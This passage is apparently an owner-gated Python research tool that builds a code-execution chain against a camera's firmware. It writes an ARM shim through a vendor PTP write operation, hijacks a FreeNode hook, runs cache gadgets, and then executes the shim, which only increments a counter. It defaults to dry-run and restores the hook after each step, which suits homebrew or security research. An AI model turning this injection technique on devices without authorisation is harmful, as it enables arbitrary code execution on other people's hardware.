#!/usr/bin/env python3
"""sidc-payload.py — T-236 Phase B payload-round tool (OWNER-GATED; dry-run default).

This tool is the A8 deliverable of T-236: it writes a host-supplied A32 shim into
the F79 window through the validated 0x1027 Write arm, verifies it by read-back,
installs firmware-resident cache-maintenance gadgets through the +0x890 FreeNode
hook, installs the shim itself, and restores the installed hook.  Every stage is
printed by --plan; --run is refused unless BOTH --run and --i-understand-this-is-
owner-gated are supplied, and Phase B is NOT authorised by the static task.

Hard boundaries (the tool enforces them):
  * op 0x1027 only for window access (Send = read, Write = write);
  * op 0x1002 / 0x1014 for the PTP session only;
  * NO 0x1025 and NO 0x1021..0x1026 anywhere (no trigger op, no COLDDATA save);
  * window writes only at offsets >= 0x400 (nothing in the COLDDATA record);
  * the original +0x890 family is always restored and verified after every hook
    write, before the card may be reseated;
  * never use 0x4000114C (it clears SCTLR cache-enable bits).

Reseat resilience (T-240): the camera drops and re-raises its USB connection on
card-in, so --run opens the device at startup and reopens it after every owner
pause, and reopens reactively if a command hits a stale handle (USBError 19).
The PTP command sequence, the restore-first abort discipline and the owner gate
are unchanged; only the transport/recovery layer moves.  Evidence:
research/tooling/T-240-reseat-resilience.md (tests/t240-reseat-resilience.py).

Merged-gadget variant (T-241, SELECTABLE, NOT the default): --merged replaces
the two flash-resident cache gadgets (0x40002618 DCCISW, then 0x40002720
ICIALLU) with the single merged routine 0x40002740, which does DCCSW (clean L1 D
by set/way) + ICIALLU in one invocation.  That turns the three-pop round into
two pops and removes the reseat between them.  0x40002740 is UNREFERENCED
resident code: 0 indexed callers, 0 raw B/BL/BLX(imm) targeting it, no literal
word, no dispatcher-table entry (T-241 re-derivation; T-236 4.3; T-238 claim 4).
Invoking it would be its first-ever call - the variant's distinct qualitative
risk, stated in research/disassembly/T-241-merged-gadget-round.md.  The default
plan and its CLI output are untouched; the owner gate is unchanged.

Post-pop image check (T-244, Failure F66): the shim increments the counter word
at A+0x1C by design, so the checks taken AFTER the payload pop compare the five
instruction words and two literal words only; the counter's value and delta are
logged as the round's headline result.  Checks taken before the payload pop keep
the full 32-byte comparison, so a counter that moves early is still caught.
Every hook-family restore, in-flow and abort-path, logs its verification outcome.

Evidence and design (all static, at repo HEAD ec7d701):
  research/disassembly/T-236-payload-round.md
  research/disassembly/T-234-freenode-hook-target.md
  research/disassembly/T-216-0x1027-window-map.md
  research/disassembly/T-221-payload-acceptance.md
  research/hardware/t226-ddi0406c-tre-semantics.md

Usage (dry-run; no USB access):
  python3 -I tools/h12/sidc-payload.py --plan
  python3 -I tools/h12/sidc-payload.py --check-image

Owner-gated live use (NOT part of T-236):
  python3 -I tools/h12/sidc-payload.py --run --i-understand-this-is-owner-gated
  python3 -I tools/h12/sidc-payload.py --restore --i-understand-this-is-owner-gated
"""
from __future__ import annotations

import argparse
import hashlib
import importlib.util
import os
import struct
import sys
import time

# --- validated constants (T-214/T-215/T-216/T-221/T-234/T-236) --------------

VID, PID = 0x04CB, 0x030A
REC_BASE = 0x40E4DF02           # F79 write window base
OP_RDWR = 0x1027                # P1 = (mode<<16)|offset ; mode 0 = Send, 1 = Write
OP_OPEN = 0x1002
OP_CLOSE = 0x1014
WINDOW_OFF_MAX = 0xFFFF
RECORD_HI = 0x400               # COLDDATA record: never write below this offset

HOOK_OFF = 0x122A               # 16-byte block; dword 1 = [VFS+0x890]
FAMILY = [0x4005B8E4, 0x4005B90C, 0x4005B72C, 0x40E62C58]  # installed block

#: Placement chosen by T-236: window offset 0x9FE, VA 0x40E4E900.
#: 0x40E4E900 mod 4 == 0 (A32 entry); 0x9FE mod 4 == 2; the whole 32-byte
#: image and the counter live in the 64-byte D line [0x900,0x940).
PLACE_OFF = 0x9FE
PLACE_VA = REC_BASE + PLACE_OFF          # 0x40E4E900
COUNTER_VA = PLACE_VA + 0x1C             # 0x40E4E91C
COUNTER_SEED = 0x5A5A0000
TAIL_TARGET = 0x4005B90C                 # the installed FreeNode hook (returns 1)

#: The five A32 instructions and the three literal words (T-236 A6).
PAYLOAD_WORDS = [
    0xE59F200C,   # ldr r2, [pc, #12]   ; r2 = &COUNTER (literal at +0x14)
    0xE5923000,   # ldr r3, [r2]
    0xE2833001,   # add r3, r3, #1
    0xE5823000,   # str r3, [r2]
    0xE59FF000,   # ldr pc, [pc, #0]    ; tail-branch to TAIL_TARGET (literal at +0x18)
    COUNTER_VA,   # +0x14 literal: address of COUNTER
    TAIL_TARGET,  # +0x18 literal: 0x4005B90C (bit 0 = 0 -> A32)
    COUNTER_SEED, # +0x1C COUNTER
]
PAYLOAD = b"".join(struct.pack("<I", w) for w in PAYLOAD_WORDS)
PAYLOAD_SHA256 = "8cb2372700b74ff8806fa133e9605d4bce38b5b04ade1273e73362db12697dd7"

#: Index of the counter word inside PAYLOAD_WORDS: the word at A+0x1C.  The
#: shim increments it on every invocation by design, so a post-pop comparison
#: that includes it can never pass a successful round (Failure F66).
PAYLOAD_COUNTER_INDEX = 0x1C // 4     # == len(PAYLOAD_WORDS) - 1


def payload_image_ok(got: list[int] | None, exempt_counter: bool = False) -> bool:
    """True if a read-back placement image equals the A6 payload.

    ``exempt_counter`` drops the counter word at A+0x1C from the comparison.
    The payload itself increments that word, so the checks taken AFTER the
    payload pop use the exemption; every earlier check keeps the full 32-byte
    comparison and still catches a counter that moved before the payload ran.
    """
    if got is None:
        return False
    n = PAYLOAD_COUNTER_INDEX if exempt_counter else len(PAYLOAD_WORDS)
    return got[:n] == PAYLOAD_WORDS[:n]


def result_line(counter: int | None) -> str:
    """The round's headline: the counter value and its delta from the seed."""
    if counter is None:
        return "ROUND RESULT: counter unreadable - n is UNKNOWN"
    delta = (counter - COUNTER_SEED) & 0xFFFFFFFF
    return (f"ROUND RESULT: counter {counter:#010x} - delta +{delta} from the "
            f"seed {COUNTER_SEED:#010x}")


#: The two flash-resident gadgets the report grades (A2/A4).  The merged
#: 0x40002740 variant is documented but not the default (see A8 in the report).
GADGET_D = 0x40002618   # DCCISW (clean+invalidate L1 D by set/way), returns 0x2000
GADGET_I = 0x40002720   # ICIALLU + DSB + ISB, leaves r0 = rec (>= 0)

#: T-241 merged variant: one call does DCCSW (clean L1 D by set/way) + ICIALLU.
#: mov r3,lr; bl 0x40002660; mov lr,r3; b 0x40002720.  Returns r0 = 0x2000
#: (positive, not 1), clobbers r0/r3/flags, restores lr, uses no stack.
#: UNREFERENCED resident code: 0 indexed callers, 0 raw B/BL/BLX(imm), no
#: literal word and no dispatcher-table entry reach it.  Selecting --merged
#: would be its first-ever invocation.
MERGED_GADGET = 0x40002740

def hook_block(target: int) -> list[int]:
    """The 16-byte +0x890 block with a chosen dword 1, neighbours preserved."""
    return [FAMILY[0], target, FAMILY[2], FAMILY[3]]

def log(msg: str) -> None:
    print(f"[{time.strftime('%H:%M:%S')}] {msg}")

def _emit(kind: str, op: int = 0, params: list[int] | None = None, comment: str = "") -> None:
    """One machine-readable plan/command line plus an optional comment."""
    if kind == "CMD":
        line = f"CMD op=0x{op:04X}"
        for i, p in enumerate(params or [], start=1):
            line += f" p{i}=0x{p:08X}"
    else:
        line = f"# {kind}"
    if comment:
        line += f"  ; {comment}"
    print(line)

def _check_image() -> int:
    if len(PAYLOAD) != 32:
        print(f"FAIL: payload length {len(PAYLOAD)} != 32")
        return 1
    sha = hashlib.sha256(PAYLOAD).hexdigest()
    print(f"payload words: {' '.join(f'{w:08X}' for w in PAYLOAD_WORDS)}")
    print(f"payload bytes: {PAYLOAD.hex()}")
    print(f"payload sha256: {sha}")
    if sha != PAYLOAD_SHA256:
        print(f"FAIL: SHA-256 differs from the recorded {PAYLOAD_SHA256}")
        return 1
    if PLACE_VA % 4 != 0:
        print(f"FAIL: entry {PLACE_VA:#x} is not A32-aligned")
        return 1
    if TAIL_TARGET & 1:
        print("FAIL: tail target has bit 0 set (Thumb)")
        return 1
    if PLACE_VA + 8 + 12 != PLACE_VA + 0x14:
        print("FAIL: lit_ctr offset")
        return 1
    if PLACE_VA + 0x10 + 8 + 0 != PLACE_VA + 0x18:
        print("FAIL: lit_orig offset")
        return 1
    print("image checks PASS")
    return 0

def plan() -> int:
    """Print every command of the two-pop payload round; send nothing."""
    print("# T-236 payload round — DRY RUN. No USB access. No device writes.")
    print(f"# slice REC={REC_BASE:#010x}; window write offsets 0x0000..0xFFFF; "
          f"placement off={PLACE_OFF:#06x} VA={PLACE_VA:#010x}")
    print(f"# payload sha256 {PAYLOAD_SHA256}")
    print()
    _emit("STEP", comment="0 baseline reads (stability double-read)")
    _emit("CMD", OP_OPEN, [1], "OpenSession(1)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "baseline: hook block [+0x122A]")
    _emit("CMD", OP_RDWR, [0x121A], "baseline: free head / in-use head [+0x121A]")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "baseline placement read #1 (stability)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "baseline placement read #2 (stability)")
    _emit("CMD", OP_RDWR, [0x3F0], "baseline: COLDDATA tail sum block [+0x3F0]")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "baseline placement read #1 again (separated)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "baseline placement read #2 again (separated)")
    print()
    _emit("STEP", comment="1 write + verify the 32-byte A32 shim")
    b0 = PAYLOAD_WORDS[0:4]
    b1 = PAYLOAD_WORDS[4:8]
    _emit("CMD", OP_RDWR, [0x10000 | PLACE_OFF] + b0,
          f"WRITE payload block A -> {PLACE_VA:#010x} (16 B)")
    _emit("CMD", OP_RDWR, [0x10000 | (PLACE_OFF + 0x10)] + b1,
          f"WRITE payload block B -> {PLACE_VA + 0x10:#010x} (16 B)")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "verify block A (expect the A6 words)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "verify block B / COUNTER seed 0x5A5A0000")
    print()
    _emit("STEP", comment="2 D-clean gadget")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(GADGET_D),
          f"install D gadget {GADGET_D:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = D gadget")
    _emit("PAUSE", comment="OWNER: remove the card (card-OUT unmount) and wait for it to settle")
    _emit("CMD", OP_RDWR, [0x121A], "post-D heads (the free must have happened)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "post-D hook block")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-D placement block A")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-D placement block B / counter untouched")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY, "RESTORE the installed hook family")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card (card-IN mount) and wait")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-mount placement block A (must be unchanged)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-mount placement block B / counter seed")
    print()
    _emit("STEP", comment="3 I-invalidate gadget")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(GADGET_I),
          f"install I gadget {GADGET_I:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = I gadget")
    _emit("PAUSE", comment="OWNER: remove the card (card-OUT unmount) and wait")
    _emit("CMD", OP_RDWR, [0x121A], "post-I heads")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "post-I hook block")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-I placement block A")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-I placement block B / counter seed")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY, "RESTORE the installed hook family")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card and wait")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-mount placement block A (must be unchanged)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-mount placement block B / counter seed")
    print()
    _emit("STEP", comment="4 execute the host payload")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(PLACE_VA),
          f"install the host payload {PLACE_VA:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = host payload")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "freshness: placement block A")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "freshness: placement block B / counter seed")
    _emit("PAUSE", comment="OWNER: remove the card (the payload should run)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x1C], "COUNTER read (+0xA1A; expect 0x5A5A0000 + n)")
    _emit("CMD", OP_RDWR, [0x121A], "post-payload heads (n from the walk pair)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "post-payload hook block")
    _emit("CMD", OP_RDWR, [0x3F0], "post-payload COLDDATA tail sum block")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY,
          "RESTORE the installed hook family BEFORE the reseat")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x1C], "final COUNTER read")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "final hook block")
    _emit("CMD", OP_CLOSE, [], "CloseSession")
    print("# dry run complete — nothing was sent")
    return 0

def plan_merged() -> int:
    """Print the T-241 merged-gadget round (TWO pops); send nothing.

    Distinct from plan(): one pop under 0x40002740 replaces the two pops under
    the referenced 0x40002618/0x40002720 pair, so one owner reseat pair (out/in)
    is removed.  The post-merged-pop head read must differ from the pre-pop
    read: that is the live proof that the merged invocation ran and returned
    >= 0 before the hook is restored.  0x40002740 is unreferenced code; this
    round would be its first-ever call.
    """
    print("# T-241 merged-gadget round (TWO pops) - DRY RUN. No USB access. No device writes.")
    print(f"# slice REC={REC_BASE:#010x}; window write offsets 0x0000..0xFFFF; "
          f"placement off={PLACE_OFF:#06x} VA={PLACE_VA:#010x}")
    print(f"# payload sha256 {PAYLOAD_SHA256}")
    print(f"# merged gadget {MERGED_GADGET:#010x}: DCCSW (clean set/way) + ICIALLU in one call.")
    print("# WARNING: that routine is UNREFERENCED resident code (0 indexed callers, 0 raw")
    print("# B/BL/BLX(imm), no literal, no dispatcher entry).  This round would be its")
    print("# first-ever invocation - see research/disassembly/T-241-merged-gadget-round.md.")
    print()
    _emit("STEP", comment="0 baseline reads (stability double-read)")
    _emit("CMD", OP_OPEN, [1], "OpenSession(1)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "baseline: hook block [+0x122A]")
    _emit("CMD", OP_RDWR, [0x121A], "baseline: free head / in-use head [+0x121A]")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "baseline placement read #1 (stability)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "baseline placement read #2 (stability)")
    _emit("CMD", OP_RDWR, [0x3F0], "baseline: COLDDATA tail sum block [+0x3F0]")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "baseline placement read #1 again (separated)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "baseline placement read #2 again (separated)")
    print()
    _emit("STEP", comment="1 write + verify the 32-byte A32 shim")
    b0 = PAYLOAD_WORDS[0:4]
    b1 = PAYLOAD_WORDS[4:8]
    _emit("CMD", OP_RDWR, [0x10000 | PLACE_OFF] + b0,
          f"WRITE payload block A -> {PLACE_VA:#010x} (16 B)")
    _emit("CMD", OP_RDWR, [0x10000 | (PLACE_OFF + 0x10)] + b1,
          f"WRITE payload block B -> {PLACE_VA + 0x10:#010x} (16 B)")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "verify block A (expect the A6 words)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "verify block B / COUNTER seed 0x5A5A0000")
    print()
    _emit("STEP", comment="2 the merged pop: one invocation does DCCSW + ICIALLU")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(MERGED_GADGET),
          f"install merged gadget {MERGED_GADGET:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = merged gadget")
    _emit("CMD", OP_RDWR, [0x121A], "pre-merged-pop heads (baseline for the must-move check)")
    _emit("PAUSE", comment="OWNER: remove the card (card-OUT unmount); the merged pop runs")
    _emit("CMD", OP_RDWR, [0x121A], "post-merged-pop heads (MUST differ from pre; no free -> abort)")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-merged-pop placement block A (must be the A6 words)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-merged-pop placement block B")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x1C],
          "post-merged-pop COUNTER (must stay seed: the payload has not run)")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY,
          "RESTORE the installed hook family BEFORE the reseat")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card (card-IN mount) and wait for it to settle")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-mount placement block A (must be unchanged)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-mount placement block B / counter seed")
    print()
    _emit("STEP", comment="3 the payload pop under the host shim")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "pre-payload placement block A")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "pre-payload placement block B")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(PLACE_VA),
          f"install the host payload {PLACE_VA:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = host payload")
    _emit("CMD", OP_RDWR, [0x121A], "pre-payload-pop heads")
    _emit("PAUSE", comment="OWNER: remove the card (the payload should run)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x1C], "COUNTER read (+0xA1A; expect 0x5A5A0000 + n)")
    _emit("CMD", OP_RDWR, [0x121A], "post-payload heads (n from the walk pair)")
    _emit("CMD", OP_RDWR, [0x3F0], "post-payload COLDDATA tail sum block")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-payload placement block A (must be unchanged)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-payload placement block B")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY,
          "RESTORE the installed hook family BEFORE the reseat")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card")
    print()
    _emit("STEP", comment="4 final reads")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x1C], "final COUNTER read")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "final hook block")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "final placement block A")
    _emit("CMD", OP_CLOSE, [], "CloseSession")
    print("# dry run complete - nothing was sent")
    return 0


def _load_writer():
    """Import the validated PtpUsb framing from sidc-write.py (same directory)."""
    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "sidc-write.py")
    spec = importlib.util.spec_from_file_location("sidc_write_mod", path)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot load {path}")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


# --- reseat resilience (T-240) ----------------------------------------------
# The camera drops and re-raises its USB connection on card-in (runbook §27,
# 2026-11-30), which kills any PTP session opened before the reseat.  The
# day-proven recovery is: release the stale handle, reset the USB port,
# re-find by VID/PID and open a fresh PTP session.  A reset is safe at any
# point of the round: the armed state persists across port resets (card in or
# out) and the +0x890 family is restored+verified before every owner reseat
# cue, so re-issuing a command after a reopen can only repeat an idempotent
# fixed-offset write (every write here is followed by a read-back).
RECONNECT_RETRIES = 3          # (reset + find + open) attempts per reconnect
RECONNECT_BACKOFF_S = 0.5      # pause between failed reconnect attempts
RESET_SETTLE_S = 0.75          # settle time after a port reset
CLEANUP_RETRIES = 5            # the restore-first cleanup gets a wider budget
EXIT_LINK_LOST = 70            # the link could not be re-established
EXIT_CLEANUP_FAILED = 71       # the hook could not be verified restored


def is_disconnect(exc: BaseException) -> bool:
    """True for a stale-handle USB error (ENODEV / "No such device").

    Scoped deliberately: libusb raises usb.core.USBError (an OSError) with
    errno 19 when the handle's device is gone.  Timeouts, protocol stalls and
    every other USB error are NOT treated as disconnects; they propagate and
    abort the round exactly as before the patch.
    """
    if not isinstance(exc, OSError):
        return False
    if getattr(exc, "errno", None) == 19:
        return True
    return "No such device" in str(exc)


class LinkLost(RuntimeError):
    """No PTP session could be re-established within the bounded budget."""


class _StaleSession(RuntimeError):
    """OpenSession answered 0x201E: the camera still holds tid 1."""


class Link:
    """One PTP session over USB that survives the camera's reseat re-enumeration.

    Two layers, both required (T-240 R1):
      * proactive: reconnect() at startup and at every owner-pause resumption;
      * reactive: read16/write16 re-establish the link once when a command hits
        a stale handle (USBError 19), then re-issue that command.
    Every write is a fixed value at a fixed offset followed by a read-back
    verification, so re-issuing one after a reopen cannot half-apply a change.
    """

    def __init__(self, factory, port_reset, log_fn=None,
                 retries: int = RECONNECT_RETRIES,
                 backoff_s: float = RECONNECT_BACKOFF_S, sleep=None):
        self._factory = factory          # () -> a PtpUsb-like transport
        self._port_reset = port_reset    # () -> None; reset + re-find + settle
        self._log = log_fn or log
        self.retries = retries
        self.backoff_s = backoff_s
        self._sleep = sleep or time.sleep
        self._p = None

    # -- handle lifecycle ---------------------------------------------------
    def _drop(self) -> None:
        p, self._p = self._p, None
        if p is not None:
            try:
                p.close()
            except Exception:
                pass

    def _open(self) -> None:
        p = self._p
        p.cmd(OP_OPEN, [1])
        code, tid, _ = p.read_reply()
        if code == 0x201E:
            raise _StaleSession("OpenSession 0x201E: the camera still holds tid 1")
        if code != 0x2001:
            raise RuntimeError(f"OpenSession failed: {code:#06x}")
        self._log(f"OpenSession OK (tid {tid})")

    def reconnect(self, reason: str, retries: int | None = None) -> None:
        """Release the stale handle, port-reset, re-find and open a session."""
        budget = self.retries if retries is None else retries
        self._log(f"reconnect: {reason}")
        self._drop()
        last: BaseException | None = None
        for attempt in range(1, budget + 1):
            try:
                self._port_reset()
                self._p = self._factory()
                self._open()
                self._log(f"reconnect: fresh session (attempt {attempt}/{budget})")
                return
            except _StaleSession as exc:
                # R3: another port reset is the proven cure for a held tid 1.
                last = exc
                self._drop()
                self._log(f"reconnect: {exc} — another port reset ({attempt}/{budget})")
            except Exception as exc:
                last = exc
                self._drop()
                self._log(f"reconnect: attempt {attempt}/{budget} failed: {exc}")
                if attempt < budget:
                    self._sleep(self.backoff_s)
        raise LinkLost(f"no session after {budget} attempts: {last}")

    # -- commands -----------------------------------------------------------
    def _op(self, fn, label: str):
        if self._p is None:
            self.reconnect(f"no live handle for {label}")
        try:
            return fn(self._p)
        except Exception as exc:
            if not is_disconnect(exc):
                raise
            self._log(f"{label}: the handle went stale ({exc})")
            self.reconnect(f"USB disconnect during {label}")
            try:
                return fn(self._p)
            except Exception as exc2:
                if is_disconnect(exc2):
                    raise LinkLost(
                        f"{label}: the link dropped again after a reopen: {exc2}") from exc2
                raise

    def read16(self, offset: int):
        return self._op(lambda p: p.read16(offset), f"read16 {offset:#06x}")

    def write16(self, offset: int, words: list[int]):
        return self._op(lambda p: p.write16(offset, list(words)), f"write16 {offset:#06x}")

    def close_session(self) -> None:
        """Best effort: the camera refuses CloseSession with 0x200A (informational)."""
        p = self._p
        if p is None:
            return
        try:
            p.close_session()
        except Exception as exc:
            self._log(f"CloseSession best-effort failed (ignored): {exc}")

    def close(self) -> None:
        self._drop()


def _usb_port_reset() -> None:
    """Port-reset the camera and let it settle (the day-proven recovery)."""
    import usb.core  # imported here so --plan/--check-image never touch USB
    dev = usb.core.find(idVendor=VID, idProduct=PID)
    if dev is None:
        raise RuntimeError("camera not found (04cb:030a)")
    dev.reset()
    time.sleep(RESET_SETTLE_S)


def _default_confirm() -> None:
    input("press Enter when done ... ")


def _pause(text: str, link: "Link | None" = None, confirm=None) -> None:
    """An owner cue: wait for the owner, then reopen the device proactively.

    The callbacks are resolved at call time so the stub suite can drive the
    round without stdin; --run uses input() and the real port reset.
    """
    log(text)
    try:
        (confirm or _default_confirm)()
    except EOFError:
        pass
    if link is not None:
        link.reconnect("owner action complete: reopen the device")


def restore_hook(link: "Link") -> bool:
    """Write the installed family over the +0x890 hook block and verify it.

    The verification outcome is always logged, success and failure alike: a
    silent safety-critical restore is exactly the F66 logging gap.
    """
    code, _ = link.write16(HOOK_OFF, FAMILY)
    code2, params = link.read16(HOOK_OFF)
    ok = code == 0x2001 and code2 == 0x2001 and list(params[1:5]) == FAMILY
    log("RESTORE +0x890 hook family: "
        + ("PASS - read back as the installed family" if ok else
           "FAIL - the slot did not read back as the installed family"))
    return ok


def run_round(link: "Link", confirm=None, merged: bool = False) -> int:
    """Owner-gated live round.  Every failure path restores the hook first.

    The link must already hold a session (run_live opens it).  A link that
    cannot be re-established aborts through the restore-first cleanup; a
    cleanup that cannot verify the restore says so loudly and returns non-zero.

    ``merged=True`` selects the T-241 two-pop variant (0x40002740); the default
    three-pop round (0x40002618 then 0x40002720) is byte-for-byte unchanged.
    """
    state: dict[str, bool] = {"hook_dirty": False}
    rc = 0                      # only read by _cleanup; a raised body keeps its exception
    try:
        rc = (_round_body_merged if merged else _round_body)(link, state, confirm)
    except LinkLost as exc:
        log(f"ABORT: the camera link could not be re-established: {exc}")
        rc = EXIT_LINK_LOST
    finally:
        rc = _cleanup(link, state, rc)
    return rc


def _round_body(link: "Link", state: dict[str, bool], confirm=None) -> int:
    """The validated command sequence (T-236 A8); unchanged by the T-240 patch."""

    def write_hook(words: list[int]) -> bool:
        state["hook_dirty"] = True      # dirty until a read-back proves otherwise
        code, _ = link.write16(HOOK_OFF, words)
        code2, params = link.read16(HOOK_OFF)
        ok = code == 0x2001 and code2 == 0x2001 and list(params[1:5]) == list(words)
        state["hook_dirty"] = not ok
        return ok

    def restore() -> bool:
        ok = write_hook(FAMILY)
        log("RESTORE +0x890 hook family: "
            + ("PASS - read back as the installed family" if ok else
               "FAIL - the slot did not read back as the installed family"))
        return ok

    def install(target: int, label: str) -> bool:
        ok = write_hook(hook_block(target))
        log(f"{label}: {'installed' if ok else 'FAILED'}")
        return ok

    def read_heads():
        code, params = link.read16(0x121A)
        if code != 0x2001 or len(params) != 5:
            return None
        return params[1], params[2]

    def read_payload():
        c1, p1 = link.read16(PLACE_OFF)
        c2, p2 = link.read16(PLACE_OFF + 0x10)
        if c1 != 0x2001 or c2 != 0x2001 or len(p1) != 5 or len(p2) != 5:
            return None
        return list(p1[1:5]) + list(p2[1:5])

    def payload_ok(label: str, exempt_counter: bool = False) -> bool:
        got = read_payload()
        if not payload_image_ok(got, exempt_counter):
            log(f"ABORT: {label}: the payload bytes are not the A6 image")
            return False
        return True

    code, params = link.read16(HOOK_OFF)
    if code != 0x2001 or list(params[1:5]) != FAMILY:
        log("ABORT: the baseline hook block is not the installed family")
        return 10
    # A1 stability double-read, separated by the head read.
    first = read_payload()
    heads0 = read_heads()
    second = read_payload()
    if first is None or second is None or first != second:
        log(f"ABORT: the placement is not stable (first={first}, second={second})")
        return 11
    log(f"placement stable: {' '.join(f'{w:08X}' for w in first)}")
    # write + verify the payload
    code, _ = link.write16(PLACE_OFF, PAYLOAD_WORDS[0:4])
    code2, _ = link.write16(PLACE_OFF + 0x10, PAYLOAD_WORDS[4:8])
    if code != 0x2001 or code2 != 0x2001 or not payload_ok("write verify"):
        log("ABORT: payload write/verify failed")
        return 12
    log("payload written and verified")

    for idx, (target, label) in enumerate([(GADGET_D, "D gadget"), (GADGET_I, "I gadget")]):
        if not install(target, label):
            return 20 + idx
        _pause("OWNER: remove the card now (card-OUT); wait for the event to settle",
               link, confirm)
        log(f"{label} post heads: {read_heads()}")
        if not payload_ok(f"{label} post-pop"):
            restore()
            return 40 + idx
        if not restore():
            log("ABORT: restore after the gadget failed")
            return 30 + idx
        _pause("OWNER: reinsert the card; wait for the mount to settle", link, confirm)
        if not payload_ok(f"{label} post-mount"):
            return 41 + idx

    if not payload_ok("pre-payload"):
        return 50
    if not install(PLACE_VA, "payload"):
        return 51
    _pause("OWNER: remove the card now (the payload should run)", link, confirm)
    code, params = link.read16(PLACE_OFF + 0x1C)
    counter = params[1] if code == 0x2001 and len(params) == 5 else None
    log(f"COUNTER: {counter if counter is None else hex(counter)} (seed {COUNTER_SEED:#x})")
    log(result_line(counter))
    log(f"post-payload heads: {read_heads()}")
    if not restore():
        log("ABORT: final restore failed — do NOT reseat until the hook is verified")
        return 60
    _pause("OWNER: reinsert the card", link, confirm)
    code, params = link.read16(PLACE_OFF + 0x1C)
    final = params[1] if code == 0x2001 and len(params) == 5 else None
    log(f"final counter: {'read failed' if final is None else hex(final)}")
    log(result_line(final))
    return 0


def _round_body_merged(link: "Link", state: dict[str, bool], confirm=None) -> int:
    """T-241 two-pop round: one merged pop (0x40002740), then the payload pop.

    P0 baseline (the T-236 stability double-read), P1 shim write+verify, P2 ONE
    pop under 0x40002740 (its post-pop heads MUST differ from the pre-pop read:
    that is the live proof that the merged invocation ran and returned >= 0),
    P3 ONE pop under the host shim (the counter/heads/COLDDATA-tail reads), P4
    final reads.  The +0x890 family is restored and verified before every
    reseat cue, exactly as in the default round.

    0x40002740 is UNREFERENCED resident code (0 indexed callers, 0 raw
    B/BL/BLX(imm), no literal, no dispatcher-table entry).  This round would be
    its first-ever call; that is the variant's distinct qualitative risk and
    the reason the default plan keeps the two referenced gadgets.
    """

    def write_hook(words: list[int]) -> bool:
